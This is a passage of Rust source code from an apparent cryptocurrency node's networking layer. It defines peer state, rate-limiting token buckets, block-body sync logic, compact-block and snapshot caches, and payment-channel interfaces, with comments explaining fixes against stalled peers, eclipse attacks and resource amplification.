    /// slots from a single IP and **suppress every outbound dial**: the
    /// anti-eclipse address book would then never be consulted. We keep them
    /// apart.
    outbound: bool,
    /// True as soon as a valid `Version` message has been received from this
    /// peer. The handshake is only complete (`handshaked`) after `Version`
    /// **then** `VerAck`: a `VerAck` alone, without `Version`, must not open
    /// access to expensive messages nor skip the anti-loop nonce check.
    version_received: bool,
    /// True as soon as **we** have sent our `Version` to this peer — on
    /// connection for an outbound one, in reply to theirs for an inbound one.
    /// We only introduce ourselves once: see the `Version` arm.
    version_sent: bool,
    handshaked: bool,
    ban_score: u32,
    /// The peer's advertised user agent, kept to read its capabilities.
    user_agent: String,
    /// True if the peer advertised the payment-channel capability in its
    /// `Version`. A peer that did not must never receive a channel message.
    channels: bool,
    /// Per-peer budget for channel messages. See [`CHAN_BUCKET_MAX`].
    chan_bucket: TokenBucket,
    /// Per-peer budget for reach messages. See [`PEER_REACH_BUCKET_MAX`].
    reach_bucket: TokenBucket,
    /// Per-peer budget for the pings it sends. See [`PING_BUCKET_MAX`].
    ping_bucket: TokenBucket,
    /// Bytes this peer can have us serve; see [`GETDATA_BUCKET_MAX`].
    getdata_bucket: TokenBucket,
    /// Last time this peer was first to bring us something we kept: a block
    /// that extended or switched our chain, or a transaction admitted to the
    /// pool. Both cost work or fees to fake; what keeps a peer out of reach of
    /// eviction (see [`eviction_candidate`]).
    last_useful: Option<Instant>,
    /// Last time this peer was first to bring us a block that extended or
    /// switched our chain: proof of work checked, no transaction counted. A
    /// peer that called us counts for its claimed height only within
    /// [`HEADERS_ANSWER_WAIT`] of it; see [`Node::max_announced_height`].
    last_block: Option<Instant>,
    /// Blocks forking below our finality depth taken from this peer while we
    /// catch up; see [`DEEP_FORK_BUDGET`].
    deep_forks: usize,
    /// Height announced by the peer at the handshake.
    start_height: u64,
    /// Compact block reconstructions waiting for transactions.
    pending: HashMap<Hash256, (CompactBlock, Vec<u32>)>,
    /// How much snapshot data this peer can still get served. See
    /// [`TokenBucket`].
    snapshot_bucket: TokenBucket,
    /// The new transactions this peer can still push. See
    /// [`TX_RATE_PER_SEC`].
    tx_bucket: TokenBucket,
    /// The unsolicited compact announcements this peer can still push.
    /// See [`CMPCT_RATE_PER_SEC`].
    cmpct_bucket: TokenBucket,
    /// The header requests this peer can still send us. See
    /// [`HEADERS_RATE_PER_SEC`].
    headers_bucket: TokenBucket,
    /// The addresses this peer can still make us record. See
    /// [`ADDR_RATE_PER_SEC`].
    addr_bucket: TokenBucket,
    /// New addresses this peer wrote into the book. See
    /// [`ADDR_NEW_PER_INBOUND`].
    addr_added: u32,
    /// New onion names this peer wrote (a peer we dialed: see
    /// [`ONION_NEW_PER_OUTBOUND`]).
    onion_added: u32,
    /// Header replies we expect from this peer. See
    /// [`MAX_EXPECTED_HEADERS`].
    expected_headers: u8,
    /// When we asked this peer for headers it has not answered yet. A height
    /// announced at the handshake is only a claim: a peer that leaves our
    /// request unanswered past [`HEADERS_ANSWER_WAIT`] no longer counts
    /// above our own height. See [`Node::max_announced_height`].
    headers_asked: Option<Instant>,
    /// When we last asked this peer for headers: a request is renewed no
    /// sooner than [`HEADERS_ANSWER_WAIT`] after it (see
    /// [`Peer::may_ask_headers`]), while the claim keeps the time of the
    /// oldest one unanswered.
    headers_renewed: Option<Instant>,
    /// Block bodies requested from this peer, and when. See [`BODY_TIMEOUT`].
    /// Never more than [`MAX_BODIES_IN_FLIGHT`] entries: see
    /// [`Peer::note_body_requested`].
    requested_bodies: HashMap<Hash256, Instant>,
    /// Bodies this peer made known to us and that we have not requested yet,
    /// for lack of an in-flight slot. Served in chain order.
    /// See [`MAX_PENDING_BODIES`].
    bodies_to_request: VecDeque<Hash256>,
    /// This peer's last batch of headers was full: it has more, to be
    /// requested again once the queue and the bodies in flight are drained.
    more_expected: bool,
    /// This peer announced a block we skipped while catching up from it:
    /// headers are owed for it, asked once the queue and the bodies in
    /// flight are drained. Cleared only when that request goes out: a short
    /// final batch answering an earlier request, which clears
    /// `more_expected`, must not clear it too, or the node said it was
    /// synced, behind, until the next announcement.
    headers_owed: bool,
    /// Instant of the last frame received from this peer.
    ///
    /// # The defect this field fixes
    ///
    /// The read loop sets a 120-second timeout on the socket, and handled its
    /// expiry like this:
    ///
    /// ```text
    ///     Err(e) if e.kind() == WouldBlock => continue,
    /// ```
    ///
    /// That is: it started waiting again, indefinitely. A peer that stops
    /// sending was therefore **never** removed. The peer count stayed at one,
    /// and the maintenance loop — which only reconnects if peers are missing
    /// — had nothing to do.
    ///
    /// A laptop whose lid is closed produces exactly that: the connection dies
    /// without any FIN or RST arriving, and the node keeps a ghost peer
    /// forever. Found by closing a MacBook — the chain stopped at height 442
    /// and never moved again.
    ///
    /// On a public network, it is also an eclipse path: opening connections
    /// and then going quiet is enough to occupy every slot.
    last_received: Instant,
    /// Instant this peer last delivered something we had **requested** — a
    /// transaction or a block body. A peer that is answering our requests, if
    /// slowly, is not withholding: on a saturated link a block body queues
    /// behind the transactions we also asked for, and the body arrives late
    /// through no fault of the peer. A requested body overdue past
    /// [`BODY_TIMEOUT`] is therefore charged as withholding only to a peer
    /// that has delivered nothing at all within that window. See
    /// [`Node::maintain_peers`].
    last_delivered: Instant,
    /// Maintenance rounds in a row in which a body requested from this peer
    /// went overdue, with no body delivered since. A peer that serves every
    /// transaction we ask for but never a block body kept `last_delivered`
    /// fresh, was never charged, and delayed each block by [`BODY_TIMEOUT`]
    /// for as long as it liked. A body, even one that arrives after it was
    /// asked elsewhere, resets it: a slow link delivers late, a withholder
    /// never. Charged at [`MAX_BODY_OVERDUE_ROUNDS`].
    body_overdue_rounds: u8,
    /// Bodies asked from this peer that went overdue, or that another peer
    /// brought first, most recent last: one of them arriving late still shows
    /// the peer delivers, and a frame carrying one is a body in transit. Those
    /// we do not have yet keep their in-flight slot (see
    /// [`Peer::continue_sync`]). Bounded by [`LATE_BODIES_MAX`].
    late_bodies: VecDeque<(Hash256, Instant)>,
    /// Instant this peer last delivered a block body we had asked it for, on
    /// time or late. Unlike `last_delivered`, no transaction refreshes it:
    /// it is what lets a late body keep its slot (see
    /// [`Peer::continue_sync`]). A peer that served the transactions we
    /// asked for and never a body kept sixteen slots for ever, made no
    /// body go overdue again, and was never charged.
    last_body_delivered: Instant,
    /// Instant of the last `Ping` sent that has gone unanswered.
    pending_ping: Option<Instant>,
    /// Transactions we asked this peer for and that have not arrived yet.
    /// Sending them is no misconduct, budget or not: see the `Tx` arm.
    /// Bounded by [`MAX_REQUESTED_TXS`].
    requested_txs: HashMap<Hash256, Instant>,
    /// Transactions this peer announced that its budget could not pay for
    /// yet: requested as soon as it refills, instead of waiting for the next
    /// offer of its pool. Bounded by [`MAX_ANNOUNCED_WAITING`].
    announced_waiting: VecDeque<Hash256>,
    /// Instant the connection was opened, fixed at creation. Used for the
    /// handshake deadline: see [`HANDSHAKE_TIMEOUT`]. Unlike `last_received`,
    /// no frame pushes it back — a connection that does not introduce itself
    /// therefore cannot extend its stay by fidgeting.
    connected_at: Instant,
    /// Number of headers received that connect to nothing known.
    ///
    /// Counts the signs that this peer is on another chain. Without this
    /// counter, two nodes with different geneses exchange blocks indefinitely
    /// that neither can connect — a defect observed by actually running two
    /// nodes, invisible in unit tests because both shared the same genesis
    /// there.
    consecutive_orphans: u32,
    /// Has the pool been offered to this peer since it connected? At the
    /// handshake if it is up to date, otherwise a minute later: a node that
    /// is still catching up cannot check a pending transaction, and refuses
    /// it. See [`MEMPOOL_OFFER_DELAY`].
    mempool_offered: bool,
    /// Protocol version the peer announced (0 before its `version`).
    version: u32,
    /// The nonce this peer introduced itself with: two connections that
    /// carry the same one lead to the same node. See the `Version` arm.
    remote_nonce: Option<u64>,
}

impl Peer {
    /// A block body arrived from this peer: if we had asked it for that body,
    /// on time or past its deadline, it is answering, and owes us no body.
    fn note_body_delivered(&mut self, bid: &Hash256) {
        let late = self.late_bodies.iter().position(|(h, _)| h == bid);
        if let Some(i) = late {
            self.late_bodies.remove(i);
        }
        if late.is_some() || self.requested_bodies.contains_key(bid) {
            self.last_delivered = Instant::now();
            self.last_body_delivered = self.last_delivered;
            self.body_overdue_rounds = 0;
        }
    }

    /// The compact form of a body we asked this peer for arrived: an answer,
    /// not the body yet. The body counts as delivered once it is whole, as
    /// with transactions (see [`Peer::body_overdue_rounds`]).
    fn note_compact_answer(&mut self, bid: &Hash256) {
        if self.requested_bodies.contains_key(bid) || self.late_bodies.iter().any(|(h, _)| h == bid)
        {
            self.last_delivered = Instant::now();
        }
    }

    /// How many more transactions can be requested from this peer now: its
    /// budget, less what is already asked and not received. Forgets the
    /// requests older than [`TX_REQUEST_MEMORY`].
    fn tx_request_room(&mut self, now: Instant) -> usize {
        self.requested_txs
            .retain(|_, at| now.duration_since(*at) < TX_REQUEST_MEMORY);
        (self.tx_bucket.level(now, TX_BUCKET_MAX, TX_RATE_PER_SEC) as usize)
            .min(MAX_REQUESTED_TXS)
            .saturating_sub(self.requested_txs.len())
    }

    /// Notes a body requested from this peer, if the in-flight room allows it.
    ///
    /// This is the only entry point into `requested_bodies`: whatever path an
    /// identifier arrives by — headers, `inv`, re-request after withholding —
    /// the table never exceeds [`MAX_BODIES_IN_FLIGHT`]. Returns true if the
    /// body is in flight (newly noted, or already).
    fn note_body_requested(&mut self, h: Hash256, now: Instant) -> bool {
        if self.requested_bodies.contains_key(&h) {
            return true;
        }
        if self.requested_bodies.len() >= MAX_BODIES_IN_FLIGHT {
            return false;
        }
        self.requested_bodies.insert(h, now);
        true
    }

    /// What a message we send to this peer commits us to expect.
    ///
    /// A requested body takes an in-flight slot; a header request opens a
    /// reply slot. This is the only place where these two counts go up, and
    /// every send to a peer goes through it: see [`Node::handle`] and
    /// [`Node::send_to`].
    fn note_sent(&mut self, m: &Message, now: Instant) {
        match m {
            Message::GetData(items) => {
                for i in items.iter().filter(|i| i.kind == InvKind::CompactBlock) {
                    self.note_body_requested(i.hash, now);
                }
            }
            Message::GetHeaders { .. } => {
                self.expected_headers = self
                    .expected_headers
                    .saturating_add(1)
                    .min(MAX_EXPECTED_HEADERS);
                if self.headers_asked.is_none() {
                    self.headers_asked = Some(now);
                }
                self.headers_renewed = Some(now);
            }
            _ => {}
        }
    }

    /// May this peer be asked for headers again? When no request is
    /// outstanding, or when the last has gone unanswered past
    /// [`HEADERS_ANSWER_WAIT`]: a peer with nothing new sends no answer at
    /// all, and its slot stayed taken for good, so that a reorganization it
    /// made later was never asked for (round 2 of red-team campaign 9).
    fn may_ask_headers(&self, now: Instant) -> bool {
        self.expected_headers == 0
            || self.headers_renewed.map_or(true, |t| {
                now.saturating_duration_since(t) > HEADERS_ANSWER_WAIT
            })
    }

    /// Stores a body to request later, if the queue has room.
    fn queue_body(&mut self, h: Hash256) {
        if self.bodies_to_request.len() < MAX_PENDING_BODIES {
            self.bodies_to_request.push_back(h);
        }
    }

    /// Moves the synchronization with this peer forward.
    ///
    /// Frees the slots of the bodies that arrived, fills the remaining ones
    /// from the queue, and — when there is nothing left either in flight or
    /// pending — asks for headers again if the peer announced more.
    ///
    /// # Why the header re-request waits for this moment
    ///
    /// It used to go out as soon as a full batch was received, with a locator
    /// that did not yet contain any of the batch's blocks: the peer replied
    /// with the same batch a second time. Here it goes out once the bodies
    /// have arrived, with an up-to-date locator, and asks for what follows.
    ///
    /// `after_progress` says whether a block from this peer has just been
    /// accepted. Only then does the height announced at the handshake
    /// authorize a re-request: on a mere batch of headers that are all known,
    /// it would make two nodes loop forever when one regards the other as a
    /// side branch. A full batch, on the other hand, always authorizes the
    /// continuation — the continuation is something other than this batch,
    /// since the locator now contains it.
    fn continue_sync(
        &mut self,
        id: u64,
        chain: &Chain,
        outgoing: &mut Vec<Outgoing>,
        now: Instant,
        after_progress: bool,
    ) {
        if !self.handshaked {
            return;
        }
        self.requested_bodies.retain(|h, _| !chain.has_block(h));
        // --- Catching up: whole blocks, not compact ones (0.4.5).
        //
        // A compact block saves bandwidth only when its transactions are
        // already in our mempool: true of a fresh block, never of an old one.
        // During a catch-up, each compact block carrying transactions cost a
        // second round trip, and they came one after the other: the next one
        // waits for its parent before asking for what it lacks. Measured
        // through a link with a 300 ms delay: one block every 2.5 seconds as
        // soon as the blocks carried transactions. Whole blocks travel sixteen
        // at a time, in one round trip.
        //
        // One request per block: a reply is capped at `REPLY_BYTE_BUDGET`,
        // and sixteen large blocks in one request would have left the last
        // ones unserved, then waited for the body deadline.
        let catching_up = self.start_height > chain.height() + MAX_BODIES_IN_FLIGHT as u64;
        // A body gone past its deadline still holds its slot until it
        // arrives or we have it from elsewhere: a slow peer is still sending
        // it. Freed at the deadline, as up to 0.6.4, the slot was refilled
        // from the same peer, and a link delivering one full block every two
        // minutes got sixteen more requests at every deadline; the list of
        // late bodies then forgot those it was still sending, their arrival
        // counted as no delivery, and both entry points of a home hub were
        // dropped as withholding while they delivered (lab bench of 0.6.5,
        // a link of 16 KiB a second).
        //
        // Only while the peer keeps delivering bodies, one within
        // `body_transit_max()`, and for `late_hold()` at most: one that
        // delivers no body frees its slots, its next requests go overdue, and
        // it is charged as before. Otherwise a peer that sent one body, or
        // only transactions, held every slot without a deadline, and a node
        // with no other peer stalled for good.
        let delivering =
            now.saturating_duration_since(self.last_body_delivered) < body_transit_max();
        let late = if delivering {
            self.late_bodies
                .iter()
                .filter(|(h, at)| late_holds(*at, now) && !chain.has_block(h))
                .count()
        } else {
            0
        };
        let mut items = Vec::new();
        while self.requested_bodies.len() + late < MAX_BODIES_IN_FLIGHT {
            let Some(h) = self.bodies_to_request.pop_front() else {
                break;
            };
            if chain.has_block(&h) || self.requested_bodies.contains_key(&h) {
                continue;
            }
            if self.note_body_requested(h, now) {
                items.push(InvItem {
                    kind: if catching_up {
                        InvKind::Block
                    } else {
                        InvKind::CompactBlock
                    },
                    hash: h,
                });
            }
        }
        if !items.is_empty() {
            if catching_up {
                for i in items {
                    outgoing.push(Outgoing {
                        peer: id,
                        message: Message::GetData(vec![i]),
                    });
                }
            } else {
                outgoing.push(Outgoing {
                    peer: id,
                    message: Message::GetData(items),
                });
            }
            return;
        }
        // Late bodies still to come count as in flight here too: headers
        // asked at every delivery while they came queued their answers
        // behind them, past the replies we expect, and an honest peer was
        // charged with headers nobody asked for.
        let drained =
            self.bodies_to_request.is_empty() && self.requested_bodies.is_empty() && late == 0;
        let has_more = self.more_expected
            || self.headers_owed
            || (after_progress && self.start_height > chain.height());
        // Not while a request is outstanding, unless it waited past
        // HEADERS_ANSWER_WAIT: one more would bring a reply beyond the
        // MAX_EXPECTED_HEADERS expected, and an honest peer charged with
        // headers nobody asked for. The marks stay for the next call.
        if drained && has_more && self.may_ask_headers(now) {
            self.more_expected = false;
            self.headers_owed = false;
            outgoing.push(Outgoing {
                peer: id,
                message: Message::GetHeaders {
                    locator: chain.locator(),
                    stop: Hash256::ZERO,
                },
            });
        }
    }
}

/// Shared state of the node.
/// A compact block built to serve a `getdata`, kept to answer the next
/// requests for the same block without rebuilding it.
///
/// # The defect this bounds (campaign 11, `cart`)
///
/// A compact block is deliberately exempt from the node-wide serving budget,
/// so a new tip never queues behind bulk reads. But building one —
/// `CompactBlock::from_block`, a siphash over every transaction id, plus
/// encoding the whole block to measure it — runs under the one global lock,
/// and nothing bounded it across peers: every one of up to [`MAX_PEERS`]
/// peers asking for the same new tip made the node redo that work, a
/// sustained slowdown on mainnet-sized blocks with no aggregate cap. The tip
/// is the same for all of them, so it is built once and reused for a short
/// while; the sender nonce still rotates every [`COMPACT_CACHE_TTL`].
struct CompactCache {
    id: Hash256,
    /// What its short identifiers are made from: one build for the peers of
    /// each kind.
    ids: crate::compact::Ids,
    built: Instant,
    block: std::sync::Arc<CompactBlock>,
    /// Encoded size of the compact block, charged to the peer's budget.
    size: usize,
    /// Encoded size of the whole block it came from, the node-wide cost.
    whole: usize,
}

/// How long a built compact block is reused before it is rebuilt with a
/// fresh sender nonce. Short enough that the nonce still rotates, long
/// enough that a burst of peers asking for a new tip share one build.
const COMPACT_CACHE_TTL: Duration = Duration::from_secs(1);

/// How many distinct recent blocks the compact cache holds at once. A
/// single entry would be thrashed by a peer alternating two recent ids, so
/// it keeps one per servable block — a few more than [`COMPACT_SERVE_WINDOW`]
/// — which bounds how many compacts can be rebuilt per [`COMPACT_CACHE_TTL`]
/// to the size of that window, however many peers ask (campaign 11, round 2,
/// `cart`). Twice that, for each has two forms ([`crate::compact::Ids`]).
const COMPACT_CACHE_MAX: usize = 2 * (COMPACT_SERVE_WINDOW as usize + 2);

/// How far below the active tip a block may be and still earn the compact
/// block's exemption from the node-wide serving budget. A compact block is
/// what a new tip travels as, and that exemption is there so a new tip never
/// queues behind bulk reads; only a recent tip needs it. A compact request
/// for an older block (an initial catch-up, or an attacker) is still
/// answered with a compact block, but charged to the node-wide budget like
/// any bulk read — otherwise a peer rotating old block ids would rebuild
/// compact blocks (a siphash over every transaction, plus the whole-block
/// encode) under the global lock with no aggregate cap, the amplifier the
/// bounded cache alone did not close (campaign 11, `cart`).
const COMPACT_SERVE_WINDOW: u64 = 6;

/// Whether `id` is the active tip or one of the last [`COMPACT_SERVE_WINDOW`]
/// blocks of the active chain — the blocks whose compact serve is exempt
/// from the node-wide budget.
fn recent_tip(chain: &Chain, id: &Hash256) -> bool {
    chain.header_of(id).is_some_and(|h| {
        chain.height().saturating_sub(h.height) <= COMPACT_SERVE_WINDOW
            && chain.active_at(h.height) == Some(*id)
    })
}

struct Shared {
    chain: Chain,
    mempool: Mempool,
    /// What all peers together may have us read to serve them, in bytes:
    /// see [`GETDATA_GLOBAL_MAX`].
    getdata_global: TokenBucket,
    /// The compact blocks recently built to serve requests, each reused for
    /// a short while; bounded to [`COMPACT_CACHE_MAX`] (see [`CompactCache`]).
    compact_cache: Vec<CompactCache>,
    /// Address book, organized by network group.
    ///
    /// Lives under the same lock as the rest: a peer that announces addresses
    /// does so in the same message as the rest of its traffic, and splitting
    /// the locks would save time that does not exist at the cost of a deadlock
    /// risk that does.
    book: AddrBook,
    /// Onion service addresses (protocol 4): see [`crate::addr::OnionBook`].
    onions: crate::addr::OnionBook,
    /// Addresses found to lead to a node this one is already connected to
    /// (same nonce, through Tor), with that nonce. Bounded: see the
    /// `Version` arm.
    aliases: HashMap<SocketAddr, u64>,
    /// Transactions refused since the tip `rejected_at` for a reason a new
    /// block can change on its own — a conflicting spend confirmed, a fee
    /// floor that a block resets — so that they are not downloaded again at
    /// every offer. Bounded by [`MAX_RECENT_REJECTS`]; emptied when the tip
    /// moves. A **full pool** refusal does not go here: it survives blocks,
    /// in `full_pool_rejected`.
    rejected: HashSet<Hash256>,
    rejected_at: Hash256,
    /// Transactions refused for lack of room, with the fee rate and size they
    /// were refused at. Unlike `rejected`, this survives block changes: a full
    /// pool does not empty merely because the tip moved. Such a transaction is
    /// requested again only once the pool could actually take it
    /// ([`Mempool::would_admit`]) — free space, or an eviction floor that fell
    /// below its rate. Without it, every peer re-offered its whole pool after
    /// each block and the node re-downloaded everything it had just refused
    /// (measured at 8.7 transactions received per accepted payment, against
    /// 1.7 before). Bounded by [`MAX_RECENT_REJECTS`]; each entry, with the
    /// height it was refused at, lasts [`FULL_POOL_REFUSAL_BLOCKS`].
    ///
    /// Keyed by `txid`, which announcements carry and which leaves the witness
    /// out: only a refusal of a copy whose witness has the sizes its schemes
    /// fix is recorded ([`Mempool::witness_is_canonical`]), so that a copy
    /// padded to a lower rate cannot get the honest one ignored.
    full_pool_rejected: HashMap<Hash256, (u64, usize, u64)>,
    /// Transactions that arrived before their parent. See
    /// [`crate::mempool::OrphanPool`].
    orphans: crate::mempool::OrphanPool,
    peers: HashMap<u64, Peer>,
    network: Network,
    /// The node's nonce: used to detect a connection to oneself.
    nonce: u64,
    /// Where to record accepted blocks. Absent in pure memory (tests).
    journal: Option<Arc<dyn crate::chain::Journal>>,
    /// The already-serialized fast-sync snapshot, kept as long as the tip
    /// does not move. Rebuilding it is expensive (state snapshot +
    /// commitment): we only do it on request, and only once per tip.
    snapshot_cache: Option<SnapshotCache>,
    /// Compact blocks we requested whose parent was still on its way.
    ///
    /// A synchronization requests up to sixteen bodies at once. When one of
    /// them carries a transaction this node has never seen - always the case
    /// for a block of the past - its reconstruction costs a round trip, and
    /// the next bodies arrive before their parent is connected. They used to
    /// be dropped without a word: the sync then stood still until the body
    /// deadline, and the honest peer was penalized for "withholding" them.
    /// Observed in 0.4.1: one block per connection, past the first block
    /// holding a large transaction. They now wait here and are resumed as
    /// soon as their parent is connected. Bounded, and only for bodies this
    /// node asked for.
    parked: Vec<(u64, Box<CompactBlock>)>,
    /// Bodies asked from a peer because another had forged them, and when:
    /// see [`Node::ask_another_for`]. Bounded by [`MAX_ASKED_AGAIN`].
    asked_again: Vec<(Hash256, u64, Instant)>,
    /// The addresses and the onion services, as peers are labeled, that had
    /// answered before this start. See [`Node::few_sources`].
    proven_before: HashSet<SocketAddr>,
    /// Since when few others confirm what this node has, if so.
    few_since: Option<Instant>,
    /// The chains that start with a block this program refused: see
    /// [`crate::refused`].
    refused: crate::refused::Refused,
    /// True once a payment-channel service is installed; gates the collection
    /// below so a node without channels pays nothing.
    channels_active: bool,
    /// Transactions of blocks connected since the last drain, for the channel
    /// watcher to scan off the chain lock. Only filled when `channels_active`.
    channel_scan: Vec<(u64, Vec<crate::tx::Transaction>)>,
    /// Transactions of blocks a reorganization took off the active chain since
    /// the last drain, handed to the channel watcher before `channel_scan`.
    channel_unscan: Vec<Hash256>,
    /// Where the owners of names can be reached ([`crate::wire::Reach`]),
    /// by identity address: only announcements whose signature checked and
    /// whose key owns a name. Bounded by [`MAX_REACH`].
    reach: HashMap<Hash256, crate::wire::Reach>,
    /// When, by this node's clock, the last announcement of each owner was
    /// kept, and the date it was signed with; kept past the eviction of the
    /// announcement itself. See [`REACH_MIN_INTERVAL`].
    reach_kept_at: HashMap<Hash256, (u64, u64)>,
    /// The newest genuine announcement of each owner that came too soon
    /// after its last one, waiting for the spacing to pass. Bounded by
    /// [`MAX_REACH`].
    reach_deferred: HashMap<Hash256, crate::wire::Reach>,
    /// When each inbound address group last arrived, within the window of
    /// [`INBOUND_ARRIVALS_PER_GROUP`].
    inbound_arrivals: HashMap<NetGroup, Vec<Instant>>,
    /// The last entry point that explained its refusal of our connection,
    /// and when, by code ([`REFUSED_GROUP_FULL`] and the others): three
    /// entries at most.
    entry_refusals: HashMap<&'static str, (SocketAddr, Instant)>,
    /// The redial wait of each entry point whose link failed: see
    /// [`DIAL_BACKOFF_BASE`]. At most [`MAX_ENTRY_POINTS`] entries.
    entry_backoff: HashMap<SocketAddr, DialBackoff>,
    /// Hang-ups of callers within their first minute, by address group,
    /// within [`INBOUND_REDIAL_WINDOW`]. See [`INBOUND_REDIALS`].
    inbound_hangups: HashMap<NetGroup, Vec<Instant>>,
    /// New addresses written by inbound peers, per address group (loopback
    /// is one), within the current hour. See [`ADDR_NEW_PER_INBOUND`].
    addr_from_inbound: HashMap<(Option<NetGroup>, bool), (Instant, u32)>,
    /// The announcements this node will still verify: a signature costs a
    /// post-quantum verification. See [`REACH_RATE_PER_SEC`].
    reach_bucket: TokenBucket,
}

/// How many requested compact blocks may wait for their parent. Two batches
/// of bodies in flight: no honest situation needs more.
const MAX_PARKED: usize = 2 * MAX_BODIES_IN_FLIGHT;

/// The served snapshot, frozen for a given tip.
struct SnapshotCache {
    tip: Hash256,
    built: Instant,
    bytes: Vec<u8>,
    height: u64,
    announced_tip: Hash256,
    commitment: Hash256,
}

/// The least time between two builds of the served snapshot.
pub const SNAPSHOT_REBUILD_EVERY: Duration = Duration::from_secs(600);

/// Rebuilds the served snapshot if the tip has moved since last time.
///
/// A client downloading while the tip advances will receive chunks of a
/// snapshot different from the announced one; its commitment check detects
/// it and it starts over. Consistency is therefore never broken silently.
fn refresh_snapshot(g: &mut Shared) {
    let tip = g.chain.tip_id();
    // Rebuilt at most every few minutes, not at every tip: the build holds
    // the node's lock, and any peer could ask for it right after each block
    // — exactly when the block's relay matters (red-team campaign 7). An
    // older snapshot is as good a start: its client fetches the blocks after
    // it like any others.
    if g.snapshot_cache
        .as_ref()
        .is_some_and(|c| c.tip == tip || c.built.elapsed() < SNAPSHOT_REBUILD_EVERY)
    {
        return;
    }
    g.snapshot_cache = g.chain.build_sync_snapshot().map(|a| {
        let bytes = a.encode();
        SnapshotCache {
            tip,
            built: Instant::now(),
            height: a.announced_height().unwrap_or(0),
            announced_tip: a.announced_tip().unwrap_or(Hash256::ZERO),
            commitment: a.announced_commitment().unwrap_or(Hash256::ZERO),
            bytes,
        }
    });
}

/// Maximum items served in reply to a single message.
///
/// An honest peer never asks for that many at once; a hostile peer will get
/// nothing more.
const MAX_SERVED_ITEMS: usize = 512;

/// Outgoing byte budget for the reply to a single message.
///
/// This is the bound that turns an amplification into a plain request. Set
/// below the protocol's `MAX_PAYLOAD`: a reply the peer could not read would
/// be nothing but one-way waste.
const REPLY_BYTE_BUDGET: usize = 4 * 1024 * 1024;

/// Reply to send after the lock is released.
struct Outgoing {
    peer: u64,
    message: Message,
}

/// What a channel component knows of the connection a frame came on: enough
/// to bind its transport handshake to this connection and to no other.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct ChannelLink {
    /// True if this node dialed the peer.
    pub outbound: bool,
    /// The nonce this node introduced itself with in its `Version`.
    pub local_nonce: u64,
    /// The nonce the peer introduced itself with in its `Version`.
    pub remote_nonce: u64,
    /// The peer announced [`crate::wire::SPLICE_CAPABILITY`].
    pub splices: bool,
    /// The peer announced [`crate::wire::SEAL_CAPABILITY`].
    pub seals: bool,
}

/// A handle that queues channel payloads to a peer, for a channel component
/// that must send on its own, in its own order — an encrypted session numbers
/// its records, and a record queued out of order is a lost one. It holds the
/// node weakly: it never keeps a stopped node alive.
#[derive(Clone)]
pub struct ChannelSender {
    shared: std::sync::Weak<Mutex<Shared>>,
    magic: [u8; 4],
    stats: Arc<Stats>,
}

impl ChannelSender {
    /// Whether the connection `peer` is still in this node's peer table.
    pub fn is_connected(&self, peer: u64) -> bool {
        self.shared
            .upgrade()
            .is_some_and(|shared| shared.lock().unwrap().peers.contains_key(&peer))
    }

    /// Whether channels are open on this node's network at its tip
    /// ([`crate::policy::reached`]): before that, [`ChannelSender::send`]
    /// sends nothing, so a channel component has no reason to work.
    pub fn channels_open(&self) -> bool {
        self.shared.upgrade().is_some_and(|shared| {
            let g = shared.lock().unwrap();
            crate::policy::reached(g.network, g.chain.height())
        })
    }

    /// Queues `payload` to `peer` as a [`Message::Channel`], if the peer is
    /// connected and channel-capable. Never waits on the network.
    ///
    /// Nor is one sent before channels open on this network
    /// ([`crate::policy::reached`]): a peer that predates them reads it as
    /// malformed.
    pub fn send(&self, peer: u64, payload: Vec<u8>) -> bool {
        let Some(shared) = self.shared.upgrade() else {
            return false;
        };
        let writer = {
            let g = shared.lock().unwrap();
            let open = crate::policy::reached(g.network, g.chain.height());
            match g.peers.get(&peer) {
                Some(p) if open && p.handshaked && channel_link(g.network, p) => {
                    Some(p.writer.clone())
                }
                _ => None,
            }
        };
        match writer {
            Some(w) => {
                if w.push(frame_of(&Message::Channel(payload), self.magic)) == Push::Full {
                    self.stats.outbox_dropped.fetch_add(1, Ordering::Relaxed);
                }
                true
            }
            None => false,
        }
    }
}

/// What a payment-channel component plugs into the node through. The node hands
/// it the bytes of an inbound channel message, the peer they came from and that
/// connection's [`ChannelLink`], and it returns the replies to send back
/// (opaque bytes, each re-wrapped in a [`Message::Channel`]) and a misconduct
/// score for a malformed one; a component that must order its own sends uses
/// the [`ChannelSender`] it is given instead. The node calls it off the chain
/// lock, so the component may do cryptography freely.
pub trait ChannelSink: Send + Sync {
    /// Handles one inbound channel frame from `peer`.
    fn deliver(&self, peer: u64, link: &ChannelLink, bytes: &[u8]) -> ChannelOutcome;

    /// Whether this component opens and accepts sealed channels, where the
    /// chain lets it: what the node's handshake announces
    /// ([`crate::wire::SEAL_CAPABILITY`]). Asked under the chain lock: it
    /// answers at once. The default does not.
    fn offers_seals(&self) -> bool {
        false
    }

    /// The latest state that the other side gave up in each sealed channel
    /// of this component, as its peers are told it ([`crate::seals::own`]):
    /// one for each output that an old state could spend. Asked once a
    /// second. The default has none.
    fn latest_seals(&self) -> Vec<crate::seals::Seal> {
        Vec::new()
    }

    /// Called once, when the component is installed, with the handle it may
    /// send through at any time. The default ignores it.
    fn attach(&self, _sender: ChannelSender) {}

    /// Called before the chain hooks below, off the chain lock, with the
    /// chain's real tip and whether the node is still catching up (its tip
    /// older than [`crate::chain::RECENT_TIP_SECS`]). A node that has not
    /// caught up does not know which outputs already exist: the channel
    /// component takes no new channel meanwhile (campaign 14, B2). The
    /// default ignores it.
    fn note_chain(&self, _tip: u64, _catching_up: bool) {}

    /// Called after each connected block, off the chain lock, with the block's
    /// transactions, the new chain `height`, and a `depth_of` oracle giving the
    /// confirmation depth (`1` in the tip) of an unspent outpoint or `None` once
    /// it is spent or absent. The component detects funding spends, confirms a
    /// buried funding, schedules delayed sweeps and settles closes, and returns
    /// the frames to send, each paired with its destination peer. The default
    /// does nothing.
    fn on_connected_block(
        &self,
        _txs: &[crate::tx::Transaction],
        _height: u64,
        _depth_of: &dyn Fn(&crate::tx::OutPoint) -> Option<(u64, crate::tx::TxOut)>,
    ) -> Vec<(u64, Vec<u8>)> {
        Vec::new()
    }

    /// Called after each connected block, off the chain lock, with a lookup of
    /// the unspent outputs paying a key hash: claims what a close paid to a
    /// channel key of a channel no longer operated. The default does nothing.
    fn recover_key_outputs(
        &self,
        _height: u64,
        _find: &dyn Fn(&crate::hash::Hash256) -> Vec<(crate::tx::OutPoint, crate::tx::TxOut)>,
    ) {
    }

    /// Called when a channel-capable peer completes the handshake, off the chain
